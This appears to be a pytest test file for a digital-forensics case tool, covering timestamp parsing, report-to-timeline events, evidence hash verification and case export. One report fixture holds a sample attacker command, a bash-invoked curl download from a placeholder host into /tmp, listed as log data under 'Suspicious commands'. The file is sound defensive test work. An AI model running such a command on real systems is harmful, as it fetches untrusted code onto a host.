# TetraTrace case tools tests — b1tw1z:3
"""Timeline parsing, custody verification and case export."""

import hashlib
import io
import json
import zipfile
from datetime import datetime, timezone
from types import SimpleNamespace as NS

from lib import case_tools as ct

REF = datetime(2026, 12, 26, 17, 0, tzinfo=timezone.utc)


def test_parse_time_formats():
    cases = {
        "2026-11-24T02:11:13  203.0.113.66 -> 10.20.30.10": "2026-11-24T02:11:13+00:00",
        "modified 2026-12-20 02:47:00 (UTC)": "2026-12-20T02:47:00+00:00",
        "    20/Dec/2026:02:03:40 +0530  198.51.100.7 GET /": "2026-12-19T20:33:40+00:00",
        "Date : Tue, 24 Nov 2026 01:58:33 +0000": "2026-11-24T01:58:33+00:00",
        "CreateDate 2025:03:01 10:00:00+05:30": "2025-03-01T04:30:00+00:00",
        "    Nov 24 02:20:23  support": "2026-11-24T02:20:23+00:00",
    }
    for line, expected in cases.items():
        when, _, _ = ct.parse_time(line, REF)
        assert when.isoformat() == expected, line
    # syslog dates in a later month than the reference belong to the year before
    when, _, approx = ct.parse_time("Dec 31 23:59:59 host", datetime(2027, 1, 2, tzinfo=timezone.utc))
    assert when.year == 2026 and approx
    assert ct.parse_time("version 1.2.3, no dates here", REF) is None
    assert ct.parse_time("0001-01-01 00:00:00", REF) is None


def test_events_follow_report_headings_and_skip_run_times():
    report = (
        "<html><body><pre style='x'>Analysis Time    : 2026-12-26 17:08:43\n"
        "2. FINDINGS\n\n"
        "[HIGH] Successful login after brute force\n"
        "    Nov 24 02:17:49  deploy from 203.0.113.66 (password) after 42 failures\n\n"
        "[MEDIUM] Suspicious commands\n"
        "    Nov 24 02:18:54  deploy: /bin/bash -c curl http://x &gt; /tmp/a\n"
        "Other section\n"
        "    2026-11-25 10:00:00  plain dated line\n</pre></body></html>"
    )
    events = ct.events_from_report(ct.report_text(report.encode()), "Logs", "Log review", "auth.log", REF)
    assert [e["severity"] for e in events] == ["HIGH", "MEDIUM", "INFO"]
    assert events[0]["text"].startswith("Successful login after brute force: deploy from 203.0.113.66")
    assert "> /tmp/a" in events[1]["text"]  # entities decoded
    assert all("Analysis" not in e["text"] for e in events)


def test_verify_files_detects_tampering(tmp_path):
    good, bad = tmp_path / "a.bin", tmp_path / "b.bin"
    good.write_bytes(b"evidence")
    bad.write_bytes(b"changed")
    sha = hashlib.sha256(b"evidence").hexdigest()
    files = [NS(id=1, display_name="a", filesize=8, hash_sha256=sha, path=str(good), task_output_id=None),
             NS(id=2, display_name="b", filesize=7, hash_sha256=sha, path=str(bad), task_output_id=None),
             NS(id=3, display_name="c", filesize=1, hash_sha256=sha, path=str(tmp_path / "gone"), task_output_id=5)]
    status = [r["status"] for r in ct.verify_files(files)]
    assert status == ["verified", "MISMATCH", "missing"]


def test_case_export_zip(tmp_path, mocker):
    report = tmp_path / "r.txt"
    report.write_text("[HIGH] Bad thing\n    2026-11-24 02:00:00  detail\n")
    out = NS(id=9, display_name="r.txt", extension="txt", data_type="report", filesize=40, path=str(report),
             created_at=REF, task_output_id=1, hash_md5="m", hash_sha1="s", hash_sha256="h", user=None,
             task_output=NS(display_name="Logs"))
    task = NS(display_name="Logs", output_files=[out], task_report=NS(priority=40, summary="SUCCESS: x"))
    wf = NS(display_name="Log review", tasks=[task], folder=None)
    evidence = NS(id=1, display_name="auth.log", filesize=5, created_at=REF, task_output_id=None,
                  hash_md5="1", hash_sha1="2", hash_sha256="3", user=NS(username="admin"), task_output=None)
    folder = NS(id=7, display_name="Case 7", created_at=REF)
    mocker.patch.object(ct, "case_folders", return_value=[folder])
    mocker.patch.object(ct, "case_files", return_value=[evidence, out])
    mocker.patch.object(ct, "case_workflows", return_value=[wf])
    mocker.patch.object(ct, "case_audit_entries", return_value=[{"action": "file.download"}])
    mocker.patch.object(ct, "build_workflow_pdf", return_value=b"%PDF-1.4 test")
    data = ct.build_case_export(None, folder, NS(username="admin"))
    z = zipfile.ZipFile(io.BytesIO(data))
    names = set(z.namelist())
    assert {"README.txt", "custody.json", "custody.csv", "evidence-hashes.csv", "timeline.csv",
            "workflows/Log-review/report.pdf", "workflows/Log-review/r.txt"} <= names
    custody = json.loads(z.read("custody.json"))
    assert custody["case"]["name"] == "Case 7" and custody["events"] == [{"action": "file.download"}]
    assert "auth.log" in z.read("evidence-hashes.csv").decode() and "r.txt" not in z.read("evidence-hashes.csv").decode()
    timeline = z.read("timeline.csv").decode()
    assert "Evidence added: auth.log" in timeline and "HIGH,Logs,Log review,r.txt,Bad thing: detail" in timeline
    assert "b1tw1z:3" in z.read("README.txt").decode()
